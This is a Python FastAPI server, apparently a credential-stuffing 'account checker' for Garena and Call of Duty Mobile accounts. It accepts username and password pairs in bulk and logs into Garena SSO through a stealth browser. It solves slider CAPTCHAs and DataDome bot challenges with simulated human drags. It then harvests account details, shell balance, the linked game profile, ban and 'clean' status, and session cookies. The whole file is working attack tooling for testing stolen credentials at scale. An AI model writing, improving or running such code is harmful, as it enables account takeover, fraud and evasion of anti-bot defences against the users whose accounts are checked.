#!/usr/bin/env python3
# pip install fastapi "uvicorn[standard]" cloakbrowser==0.6.5 pydantic playwright
# uvicorn codm_server:app --host 0.0.0.0 --port 8000 --workers 1
#
# Async job mode — POST /check returns job_id immediately (avoids Instabox 502
# on long slider solves). Poll GET /job/{id} until status=done.

from __future__ import annotations

import asyncio
import json
import logging
import math
import os
import random
import re
import time
import uuid
from contextlib import asynccontextmanager
from typing import Any, Dict, List, Optional, Tuple

from fastapi import FastAPI, HTTPException
from fastapi.responses import JSONResponse
from pydantic import BaseModel

HOST          = os.getenv("HOST", "0.0.0.0")
PORT          = int(os.getenv("PORT", "8000"))
POOL_SIZE     = int(os.getenv("POOL_SIZE", "1"))
HEADLESS      = os.getenv("HEADLESS", "0") == "1"
CHECK_TIMEOUT = int(os.getenv("CHECK_TIMEOUT", "90"))
CLOAK_LICENSE = os.getenv("CLOAKBROWSER_LICENSE_KEY") or None
os.environ.setdefault("CLOAKBROWSER_SUPPRESS_FONT_WARNING", "1")

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
)
log = logging.getLogger("codm-server")

# ── Browser backend ─────────────────────────────────────────────────────
_BACKEND = None
_launch_async = None

try:
    from cloakbrowser import launch_async as _cloak_launch_async
    _launch_async = _cloak_launch_async
    _BACKEND = "cloak"
    log.info("backend: cloakbrowser launch_async")
except Exception as e_cloak:
    log.warning("cloakbrowser unavailable (%s); trying playwright", e_cloak)
    try:
        from playwright.async_api import async_playwright as _async_playwright

        async def _pw_launch_async(headless: bool = True, **kwargs: Any) -> Any:
            pw = await _async_playwright().start()
            browser = await pw.chromium.launch(
                headless=headless,
                args=[
                    "--no-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-blink-features=AutomationControlled",
                    "--disable-gpu",
                ],
            )
            browser._pw = pw
            return browser

        _launch_async = _pw_launch_async
        _BACKEND = "playwright"
        log.info("backend: playwright async chromium")
    except Exception as e_pw:
        raise SystemExit(f"no browser backend: cloak={e_cloak} pw={e_pw}") from e_pw


class BrowserPool:
    def __init__(self, size: int):
        self.size = max(1, size)
        self._queue: asyncio.Queue = asyncio.Queue()
        self._all: List[Any] = []

    async def start(self) -> None:
        log.info("launching %s browser(s) via %s headless=%s", self.size, _BACKEND, HEADLESS)
        for i in range(self.size):
            b = await self._launch_one(i)
            self._all.append(b)
            await self._queue.put(b)
            log.info("  [%s/%s] ready", i + 1, self.size)

    async def _launch_one(self, idx: int) -> Any:
        kwargs: Dict[str, Any] = {"headless": HEADLESS}
        if _BACKEND == "cloak":
            kwargs["args"] = [
                "--no-sandbox", "--disable-dev-shm-usage",
                "--disable-blink-features=AutomationControlled", "--disable-gpu",
            ]
            if CLOAK_LICENSE:
                kwargs["license_key"] = CLOAK_LICENSE
            try:
                return await _launch_async(**kwargs, humanize=True)
            except TypeError:
                return await _launch_async(**kwargs)
        return await _launch_async(headless=HEADLESS)

    async def acquire(self) -> Any:
        return await self._queue.get()

    async def release(self, browser: Any) -> None:
        await self._queue.put(browser)

    async def stop(self) -> None:
        for browser in self._all:
            try:
                close = getattr(browser, "close", None)
                if close:
                    r = close()
                    if asyncio.iscoroutine(r):
                        await r
                pw = getattr(browser, "_pw", None)
                if pw is not None:
                    stop = getattr(pw, "stop", None)
                    if stop:
                        r = stop()
                        if asyncio.iscoroutine(r):
                            await r
            except Exception:
                pass
        self._all.clear()


async def _maybe_await(x: Any) -> Any:
    if asyncio.iscoroutine(x):
        return await x
    return x


async def _fetch_json(page: Any, url: str) -> Optional[Any]:
    js = (
        "(async () => { try {"
        f"  const r = await fetch({json.dumps(url)}, {{credentials: 'include'}});"
        "  if (!r.ok) return {__status: r.status};"
        "  return await r.json();"
        "} catch (e) { return {__error: String(e)}; } })()"
    )
    try:
        result = page.evaluate(js)
        if asyncio.iscoroutine(result):
            result = await result
        return result
    except Exception:
        return None


async def _fill_first(page: Any, selectors: List[str], value: str) -> bool:
    for sel in selectors:
        try:
            r = page.fill(sel, value, timeout=4000)
            if asyncio.iscoroutine(r):
                await r
            return True
        except Exception:
            continue
    return False


async def _click_first(page: Any, selectors: List[str]) -> bool:
    for sel in selectors:
        try:
            r = page.click(sel, timeout=4000)
            if asyncio.iscoroutine(r):
                await r
            return True
        except Exception:
            continue
    return False


def _mask_email(email: str) -> str:
    if not email or "@" not in email:
        return email
    local, _, domain = email.partition("@")
    if len(local) <= 2:
        return f"{local[0]}***@{domain}"
    return f"{local[0]}{'*' * (len(local) - 2)}{local[-1]}@{domain}"


def _mask_phone(phone: str) -> str:
    digits = re.sub(r"\D", "", phone)
    if len(digits) < 6:
        return phone
    return f"+{digits[:-6]}{'*' * 4}{digits[-2:]}"


# ── Slider (MLBB human-drag, generic selectors) ─────────────────────────

# ── Slider + DataDome (Garena modal: "Slide right to secure your access") ─
_SLIDER_FIND_JS = r"""() => {
  function boxOf(el) {
    if (!el) return null;
    const r = el.getBoundingClientRect();
    if (r.width < 6 || r.height < 6) return null;
    return r;
  }
  // 1) explicit known handles
  const sels = [
    '#aliyunCaptcha-sliding-slider',
    '.nc_iconfont.btn_slide', '.btn_slide',
    '.geetest_slider_button', '.geetest_btn',
    '[class*="slider-btn"]', '[class*="slide-btn"]',
    '[class*="slider"] [class*="handler"]',
    '[class*="captcha"] [class*="slider"]',
    'div[role="slider"]',
  ];
  for (const sel of sels) {
    const el = document.querySelector(sel);
    const r = boxOf(el);
    if (!r) continue;
    const wrap = el.closest('#aliyunCaptcha-sliding-wrapper')
      || el.closest('[class*="slider"]')
      || el.closest('[class*="captcha"]')
      || el.parentElement;
    const pr = wrap ? wrap.getBoundingClientRect() : r;
    return {x:r.x,y:r.y,w:r.width,h:r.height,mt:Math.max(40, pr.width - r.width),sel};
  }

  // 2) Garena / DataDome style: find "Slide right" text, then the track + handle
  const all = Array.from(document.querySelectorAll('div,span,p,button,a'));
  let label = null;
  for (const n of all) {
    const t = (n.innerText || n.textContent || '').trim();
    if (/slide\s+right/i.test(t) && t.length < 60) { label = n; break; }
  }
  if (label) {
    // climb to modal/container
    let root = label;
    for (let i = 0; i < 8 && root.parentElement; i++) {
      root = root.parentElement;
      const rr = root.getBoundingClientRect();
      if (rr.width > 180 && rr.height > 80) break;
    }
    // prefer a button / [role=button] / left-most small square control inside root
    const candidates = Array.from(root.querySelectorAll('button, [role="button"], div, span'))
      .map(el => ({el, r: el.getBoundingClientRect()}))
      .filter(o => o.r.width >= 18 && o.r.width <= 64 && o.r.height >= 18 && o.r.height <= 64);
    // handle is usually left-most
    candidates.sort((a,b) => a.r.x - b.r.x);
    const handle = candidates[0];
    const track = root.getBoundingClientRect();
    if (handle) {
      const r = handle.r;
      return {
        x:r.x, y:r.y, w:r.width, h:r.height,
        mt: Math.max(80, track.right - r.x - r.width - 8),
        sel: 'garena-slide-right'
      };
    }
    // fallback: drag from left of container
    return {
      x: track.x + 12, y: track.y + track.height * 0.72,
      w: 28, h: 28, mt: Math.max(120, track.width - 60),
      sel: 'garena-track-fallback'
    };
  }

  // 3) any visible horizontal track with a knob
  const tracks = Array.from(document.querySelectorAll('[class*="slide"], [class*="captcha"], [class*="verify"]'));
  for (const tr of tracks) {
    const pr = tr.getBoundingClientRect();
    if (pr.width < 120 || pr.height < 20 || pr.height > 120) continue;
    const knobs = Array.from(tr.querySelectorAll('*'))
      .map(el => ({el, r: el.getBoundingClientRect()}))
      .filter(o => o.r.width >= 16 && o.r.width <= 56 && o.r.height >= 16 && o.r.height <= 56);
    knobs.sort((a,b) => a.r.x - b.r.x);
    if (knobs[0]) {
      const r = knobs[0].r;
      return {x:r.x,y:r.y,w:r.width,h:r.height,mt:Math.max(40, pr.width - r.width),sel:'generic-track'};
    }
  }
  return null;
}"""


async def _dispatch_touch(cdp: Any, etype: str, x: float, y: float, keep: bool = False) -> None:
    pts: List[Dict[str, Any]] = [] if keep else [{
        "x": float(x), "y": float(y), "radiusX": 6, "radiusY": 6, "force": 1, "id": 1,
    }]
    try:
        await cdp.send("Input.dispatchTouchEvent", {"type": etype, "touchPoints": pts})
    except Exception:
        pass


async def _human_drag(ctx: Any, page: Any, sx: float, sy: float, dist: float) -> bool:
    R = lambda a, b: a + random.random() * (b - a)
    pts: List[Dict[str, float]] = []
    x = 0.0
    acc_end = dist * R(0.22, 0.38)
    for i in range(2 + int(random.random() * 2)):
        x += R(3, 8) * (1 + i * 0.5)
        if x > acc_end:
            x = acc_end
            break
        pts.append({"x": x, "d": R(8, 14)})
    nf = 5 + int(random.random() * 4)
    rem = dist - x
    for i in range(nf):
        step = rem / max(1, (nf - i)) * R(0.75, 1.15)
        if step < 3 or x + step >= dist - 1:
            break
        x += step
        pts.append({"x": x, "d": R(3, 7)})
    # overshoot + settle (helps some captchas)
    pts.append({"x": dist + R(2, 6), "d": R(8, 14)})
    pts.append({"x": dist + R(-2, 1), "d": R(6, 10)})
    pts.append({"x": dist, "d": R(4, 8)})

    # CDP touch
    try:
        cdp = await ctx.new_cdp_session(page)
        await _dispatch_touch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(20, 40) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.2 * math.sin(math.pi * prog)
            dy = wb * R(0.3, 0.9)
            await _dispatch_touch(cdp, "touchMove", sx + p["x"], sy + dy)
            await asyncio.sleep(p["d"] / 1000)
        await _dispatch_touch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception as e:
        log.debug("touch drag fail: %s", e)

    # mouse
    try:
        await _maybe_await(page.mouse.move(sx, sy))
        await asyncio.sleep(R(30, 60) / 1000)
        await _maybe_await(page.mouse.down())
        await asyncio.sleep(R(20, 40) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.2 * math.sin(math.pi * prog)
            dy = wb * R(0.3, 0.9)
            await _maybe_await(page.mouse.move(sx + p["x"], sy + dy, steps=2))
            await asyncio.sleep(p["d"] / 1000)
        await _maybe_await(page.mouse.up())
        return True
    except Exception as e:
        log.warning("mouse drag fail: %s", e)
        return False


async def _slider_still_visible(page: Any) -> bool:
    try:
        return (await page.evaluate(_SLIDER_FIND_JS)) is not None
    except Exception:
        return False


async def _collect_cookies_map(ctx: Any) -> Dict[str, str]:
    out: Dict[str, str] = {}
    try:
        for c in await ctx.cookies():
            out[c.get("name", "")] = c.get("value", "")
    except Exception:
        pass
    return out


async def _solve_slider(page: Any, ctx: Any, attempt: int = 0) -> Tuple[bool, str]:
    try:
        box = await page.evaluate(_SLIDER_FIND_JS)
    except Exception as e:
        return False, f"eval_err:{e}"
    if not box:
        return True, "no_slider"

    for _ in range(20):
        try:
            box = await page.evaluate(_SLIDER_FIND_JS)
        except Exception:
            box = None
        if box and float(box.get("w") or 0) >= 8:
            break
        await asyncio.sleep(0.12)
    if not box:
        return False, "slider_not_ready"

    # try a few distances: measured, full-ish, short undershoot
    base = float(box.get("mt") or 280)
    distances = [
        min(340.0, max(60.0, base)),
        min(340.0, max(60.0, base * 0.92)),
        min(340.0, max(60.0, base * 0.78)),
        260.0, 300.0, 220.0,
    ]
    # unique preserve order
    seen = set()
    dists: List[float] = []
    for d in distances:
        k = int(d)
        if k not in seen:
            seen.add(k)
            dists.append(float(k))

    sx = float(box["x"]) + float(box["w"]) / 2
    sy = float(box["y"]) + float(box["h"]) / 2
    log.info("slider FOUND sel=%s box=(%.0f,%.0f) mt=%.0f attempt=%s",
             box.get("sel"), box["x"], box["y"], base, attempt)

    verify_ok = {"value": False}

    async def on_response(response: Any) -> None:
        url = getattr(response, "url", "") or ""
        low = url.lower()
        if not any(k in low for k in ("verify", "captcha", "datadome", "slide", "challenge", "check")):
            return
        try:
            text = await response.text()
            if any(s in text for s in (
                '"VerifyResult":true', '"success":true', '"Success":true',
                '"code":0', '"passed":true', '"cookie"',
            )):
                verify_ok["value"] = True
        except Exception:
            pass

    try:
        page.on("response", on_response)
    except Exception:
        pass

    pre = await _collect_cookies_map(ctx)

    for di, dist in enumerate(dists[:4]):
        log.info("slider drag try=%s dist=%.0f", di + 1, dist)
        ok_drag = await _human_drag(ctx, page, sx, sy, dist)
        if not ok_drag:
            continue
        for _ in range(35):
            if verify_ok["value"]:
                try:
                    page.remove_listener("response", on_response)
                except Exception:
                    pass
                return True, "verify_confirmed"
            if not await _slider_still_visible(page):
                await asyncio.sleep(0.35)
                if not await _slider_still_visible(page):
                    try:
                        page.remove_listener("response", on_response)
                    except Exception:
                        pass
                    return True, "hidden"
            # datadome / new cookie appeared
            post = await _collect_cookies_map(ctx)
            if post.get("datadome") and post.get("datadome") != pre.get("datadome"):
                try:
                    page.remove_listener("response", on_response)
                except Exception:
                    pass
                return True, "datadome_cookie"
            await asyncio.sleep(0.1)
        # reset handle by small page wait before next distance
        await asyncio.sleep(0.4)

    try:
        page.remove_listener("response", on_response)
    except Exception:
        pass
    return False, "slider_still_visible"


async def _solve_slider_retries(page: Any, ctx: Any, max_tries: int = 3) -> Tuple[bool, str]:
    last = "no_try"
    for i in range(1, max_tries + 1):
        ok, reason = await _solve_slider(page, ctx, attempt=i)
        last = reason
        log.info("slider result try=%s → %s", i, reason)
        if ok:
            return True, reason
        await asyncio.sleep(0.5)
    return False, last


async def _attach_datadome_watch(page: Any, ctx: Any, bag: Dict[str, str]) -> None:
    """Keep latest datadome cookie in bag for response metadata."""
    async def _sync() -> None:
        try:
            for c in await ctx.cookies():
                if c.get("name") == "datadome":
                    bag["datadome"] = c.get("value") or ""
        except Exception:
            pass

    async def on_response(response: Any) -> None:
        url = getattr(response, "url", "") or ""
        if "datadome" in url.lower() or "captcha" in url.lower():
            await _sync()
        # also scan set-cookie via headers if exposed
        try:
            headers = response.headers
            sc = headers.get("set-cookie") or headers.get("Set-Cookie") or ""
            if "datadome=" in sc:
                m = re.search(r"datadome=([^;]+)", sc)
                if m:
                    bag["datadome"] = m.group(1)
        except Exception:
            pass

    try:
        page.on("response", on_response)
    except Exception:
        pass
    await _sync()

# ── Check core ──────────────────────────────────────────────────────────
async def do_check(browser: Any, account: str, password: str) -> Dict[str, Any]:
    result: Dict[str, Any] = {
        "ok": False, "account": account, "password": password,
        "uid": None, "username": None, "country": None,
        "email_display": None, "formatted_mobile": None,
        "shell_balance": 0, "has_codm": False, "is_clean": False,
        "codm_uid": None, "codm_nickname": None, "codm_level": 0,
        "codm_region": None, "error": None, "elapsed_ms": 0, "slider": None, "datadome": None,
    }
    t0 = time.time()
    page = None
    ctx = None
    try:
        new_page = getattr(browser, "new_page", None)
        if new_page is None:
            ctx = await _maybe_await(browser.new_context(has_touch=True))
            page = await _maybe_await(ctx.new_page())
        else:
            try:
                page = await _maybe_await(browser.new_page())
                ctx = browser
            except Exception:
                ctx = await _maybe_await(browser.new_context(has_touch=True))
                page = await _maybe_await(ctx.new_page())

        await _maybe_await(page.set_default_timeout(30000))
        await _maybe_await(page.set_default_navigation_timeout(45000))

        dd_bag: Dict[str, str] = {}
        await _attach_datadome_watch(page, ctx, dd_bag)

        await _maybe_await(page.goto(
            "https://sso.garena.com/universal/login"
            "?app_id=10100&redirect_uri=https%3A%2F%2Faccount.garena.com%2F&locale=en",
            wait_until="domcontentloaded",
        ))
        await asyncio.sleep(1.2)

        # wait a moment for captcha iframe/modal to paint
        for _ in range(10):
            if await _slider_still_visible(page):
                break
            await asyncio.sleep(0.2)

        ok_s, reason_s = await _solve_slider_retries(page, ctx, 3)
        result["slider"] = reason_s
        if dd_bag.get("datadome"):
            result["datadome"] = dd_bag["datadome"][:80]

        if not await _fill_first(page, [
            'input[name="account"]', "#account", 'input[type="text"]',
        ], account):
            result["error"] = "account field not found"
            return result

        await asyncio.sleep(0.3)
        if not await _click_first(page, [
            'button[type="submit"]', "button:has-text('Next')",
            'button:has-text("Continue")', ".btn-login",
        ]):
            await _maybe_await(page.press('input[name="account"], #account', "Enter"))

        await asyncio.sleep(0.5)
        ok_s, reason_s = await _solve_slider_retries(page, ctx, 3)
        result["slider"] = reason_s

        try:
            await _maybe_await(page.wait_for_selector('input[type="password"]', timeout=12000))
        except Exception:
            ok_s, reason_s = await _solve_slider_retries(page, ctx, 3)
            result["slider"] = reason_s
            try:
                await _maybe_await(page.wait_for_selector('input[type="password"]', timeout=8000))
            except Exception:
                err = await _maybe_await(page.query_selector('.error, [class*="error"], [class*="alert"]'))
                text = (await _maybe_await(err.inner_text())).strip() if err else ""
                result["error"] = f"account rejected: {text[:120] or reason_s or 'unknown'}"
                return result

        await asyncio.sleep(0.3)
        await _fill_first(page, [
            'input[type="password"][name="password"]',
            'input[name="password"]', 'input[type="password"]',
        ], password)
        await asyncio.sleep(0.2)
        if not await _click_first(page, [
            'button[type="submit"]', "button:has-text('Log In')", "button:has-text('Login')",
        ]):
            await _maybe_await(page.press('input[type="password"]', "Enter"))

        await asyncio.sleep(0.7)
        ok_s, reason_s = await _solve_slider_retries(page, ctx, 3)
        result["slider"] = reason_s

        try:
            await _maybe_await(page.wait_for_url(
                lambda u: "account.garena.com" in u and "sso.garena.com" not in u,
                timeout=30000,
            ))
        except Exception:
            ok_s, reason_s = await _solve_slider_retries(page, ctx, 2)
            result["slider"] = reason_s
            try:
                await _maybe_await(page.wait_for_url(
                    lambda u: "account.garena.com" in u and "sso.garena.com" not in u,
                    timeout=18000,
                ))
            except Exception:
                two_fa = await _maybe_await(page.query_selector(
                    'input[name="otp"], input[name="code"], [class*="two-factor"], [class*="2fa"]'
                ))
                if two_fa:
                    result["error"] = "2FA required"
                    return result
                if await _slider_still_visible(page):
                    result["error"] = f"slider blocked: {reason_s}"
                    return result
                err = await _maybe_await(page.query_selector('.error, [class*="error"], [class*="alert"]'))
                if err:
                    text = (await _maybe_await(err.inner_text())).strip()
                    result["error"] = f"login failed: {text[:120]}"
                    return result
                result["error"] = "login timeout"
                return result

        await asyncio.sleep(1.2)

        acc = await _fetch_json(page, "https://account.garena.com/api/account/get")
        if not isinstance(acc, dict) or "__error" in acc or "__status" in acc:
            result["error"] = "account api blocked"
            return result
        if "uid" not in acc and isinstance(acc.get("data"), dict):
            acc = acc["data"]

        result["uid"] = str(acc.get("uid") or acc.get("user_id") or acc.get("id") or "") or None
        result["username"] = acc.get("username") or acc.get("nickname") or acc.get("name")
        result["country"] = acc.get("country") or acc.get("country_code")
        email = acc.get("email") or ""
        mobile = acc.get("mobile") or acc.get("phone") or ""
        result["email_display"] = _mask_email(email) if email else None
        result["formatted_mobile"] = _mask_phone(mobile) if mobile else None
        try:
            result["shell_balance"] = int(
                acc.get("shell") or acc.get("shell_balance") or acc.get("garena_shell") or 0
            )
        except Exception:
            result["shell_balance"] = 0

        games = await _fetch_json(page, "https://account.garena.com/api/account/get_game_bind_list")
        game_list: List[Any] = []
        if isinstance(games, dict):
            game_list = (
                games.get("game_list") or games.get("games")
                or games.get("data") or games.get("list") or []
            )
        elif isinstance(games, list):
            game_list = games

        has_codm = False
        for g in game_list:
            if not isinstance(g, dict):
                continue
            name = str(g.get("game_name") or g.get("name") or "").upper()
            app_id = str(g.get("app_id") or g.get("appid") or g.get("id") or "")
            if "CODM" in name or "CALL OF DUTY" in name or app_id == "10100":
                has_codm = True
                result["codm_uid"] = str(
                    g.get("uid") or g.get("role_uid") or g.get("game_uid") or ""
                ) or None
                result["codm_nickname"] = g.get("nickname") or g.get("role_name") or g.get("ign")
                try:
                    result["codm_level"] = int(g.get("level") or g.get("role_level") or 0)
                except Exception:
                    result["codm_level"] = 0
                result["codm_region"] = g.get("region") or g.get("server") or result["country"]
                break
        result["has_codm"] = has_codm

        security = await _fetch_json(page, "https://account.garena.com/api/account/get_security_status")
        if isinstance(security, dict) and "__error" not in security:
            banned = bool(security.get("is_banned") or security.get("banned"))
            has_email = bool(security.get("email_bound") or security.get("has_email"))
            has_mobile = bool(security.get("mobile_bound") or security.get("has_mobile"))
            has_2fa = bool(security.get("has_2fa") or security.get("twofa_enabled"))
            result["is_clean"] = (not banned) and (has_email or has_mobile or has_2fa)
        else:
            result["is_clean"] = has_codm and bool(result["email_display"] or result["formatted_mobile"])

        if dd_bag.get("datadome"):
            result["datadome"] = dd_bag["datadome"][:120]
        # surface cookies useful for later API calls
        try:
            result["cookies"] = await _collect_cookies_map(ctx)
        except Exception:
            pass
        result["ok"] = True
        return result
    except Exception as exc:
        result["error"] = f"{type(exc).__name__}: {str(exc)[:120]}"
        return result
    finally:
        result["elapsed_ms"] = int((time.time() - t0) * 1000)
        if page is not None:
            try:
                r = page.close()
                if asyncio.iscoroutine(r):
                    await r
            except Exception:
                pass


# ── Job queue (avoids Instabox gateway timeout / 502) ───────────────────
pool: Optional[BrowserPool] = None
sem: Optional[asyncio.Semaphore] = None
started_at = time.time()

_jobs: Dict[str, Dict[str, Any]] = {}
_job_lock = asyncio.Lock()
_work_q: asyncio.Queue = asyncio.Queue()


async def _worker_loop() -> None:
    while True:
        job_id = await _work_q.get()
        try:
            async with _job_lock:
                job = _jobs.get(job_id)
                if not job:
                    continue
                job["status"] = "running"
                job["started_at"] = time.time()
                account = job["account"]
                password = job["password"]

            if not pool or not sem:
                result = {
                    "ok": False, "account": account, "password": password,
                    "error": "server not ready",
                }
            else:
                async with sem:
                    browser = await pool.acquire()
                    try:
                        result = await asyncio.wait_for(
                            do_check(browser, account, password),
                            timeout=CHECK_TIMEOUT,
                        )
                    except asyncio.TimeoutError:
                        result = {
                            "ok": False, "account": account, "password": password,
                            "error": "check timeout", "elapsed_ms": CHECK_TIMEOUT * 1000,
                        }
                    except Exception as e:
                        result = {
                            "ok": False, "account": account, "password": password,
                            "error": f"{type(e).__name__}: {e}",
                        }
                    finally:
                        await pool.release(browser)

            async with _job_lock:
                job = _jobs.get(job_id)
                if job:
                    job["status"] = "done"
                    job["result"] = result
                    job["finished_at"] = time.time()
        except Exception as e:
            log.exception("worker error job=%s: %s", job_id, e)
            async with _job_lock:
                job = _jobs.get(job_id)
                if job:
                    job["status"] = "done"
                    job["result"] = {
                        "ok": False, "account": job.get("account"),
                        "password": job.get("password"),
                        "error": f"worker: {type(e).__name__}: {e}",
                    }
        finally:
            _work_q.task_done()


async def _janitor() -> None:
    while True:
        await asyncio.sleep(60)
        now = time.time()
        async with _job_lock:
            dead = [k for k, v in _jobs.items() if now - v.get("created_at", now) > 600]
            for k in dead:
                _jobs.pop(k, None)


@asynccontextmanager
async def lifespan(app: FastAPI):
    global pool, sem
    pool = BrowserPool(POOL_SIZE)
    await pool.start()
    sem = asyncio.Semaphore(POOL_SIZE)
    # one worker per pool slot is enough; queue serializes beyond that
    for _ in range(max(1, POOL_SIZE)):
        asyncio.create_task(_worker_loop())
    asyncio.create_task(_janitor())
    log.info("ready. backend=%s pool=%s headless=%s (async jobs)", _BACKEND, POOL_SIZE, HEADLESS)
    yield
    if pool:
        await pool.stop()


app = FastAPI(title="CODM Checker Server", version="1.4.0", lifespan=lifespan)


class CheckRequest(BaseModel):
    account: str
    password: str
    # if true, block until done (may 502 on Instabox). default async job.
    wait: bool = False


@app.get("/health")
async def health() -> Dict[str, Any]:
    async with _job_lock:
        queued = sum(1 for j in _jobs.values() if j["status"] == "queued")
        running = sum(1 for j in _jobs.values() if j["status"] == "running")
    return {
        "ok": True,
        "uptime_s": int(time.time() - started_at),
        "backend": _BACKEND,
        "pool_size": POOL_SIZE,
        "headless": HEADLESS,
        "queue": pool._queue.qsize() if pool else 0,
        "jobs_queued": queued,
        "jobs_running": running,
    }


@app.post("/check")
async def check(req: CheckRequest) -> JSONResponse:
    if not req.account or not req.password:
        raise HTTPException(400, "account and password required")

    # optional sync path (local only — Instabox will 502)
    if req.wait:
        if not pool or not sem:
            raise HTTPException(503, "server not ready")
        async with sem:
            browser = await pool.acquire()
            try:
                result = await asyncio.wait_for(
                    do_check(browser, req.account, req.password),
                    timeout=CHECK_TIMEOUT,
                )
            except asyncio.TimeoutError:
                result = {
                    "ok": False, "account": req.account, "password": req.password,
                    "error": "check timeout", "elapsed_ms": CHECK_TIMEOUT * 1000,
                }
            finally:
                await pool.release(browser)
        return JSONResponse(result)

    job_id = uuid.uuid4().hex[:12]
    async with _job_lock:
        _jobs[job_id] = {
            "id": job_id,
            "status": "queued",
            "account": req.account,
            "password": req.password,
            "created_at": time.time(),
            "result": None,
        }
    await _work_q.put(job_id)
    # return immediately — gateway stays happy
    return JSONResponse({
        "job_id": job_id,
        "status": "queued",
        "poll": f"/job/{job_id}",
    })


@app.get("/job/{job_id}")
async def job_status(job_id: str) -> JSONResponse:
    async with _job_lock:
        job = _jobs.get(job_id)
        if not job:
            raise HTTPException(404, "job not found")
        status = job["status"]
        if status == "done":
            result = job.get("result") or {"ok": False, "error": "empty result"}
            return JSONResponse({"job_id": job_id, "status": "done", "result": result})
        return JSONResponse({
            "job_id": job_id,
            "status": status,
            "age_s": int(time.time() - job["created_at"]),
        })


@app.post("/bulk")
async def bulk(reqs: List[CheckRequest]) -> JSONResponse:
    """Enqueue many; returns job ids immediately."""
    ids = []
    for req in reqs:
        job_id = uuid.uuid4().hex[:12]
        async with _job_lock:
            _jobs[job_id] = {
                "id": job_id,
                "status": "queued",
                "account": req.account,
                "password": req.password,
                "created_at": time.time(),
                "result": None,
            }
        await _work_q.put(job_id)
        ids.append(job_id)
    return JSONResponse({"job_ids": ids})


if __name__ == "__main__":
    import uvicorn
    uvicorn.run("codm_server:app", host=HOST, port=PORT, workers=1)
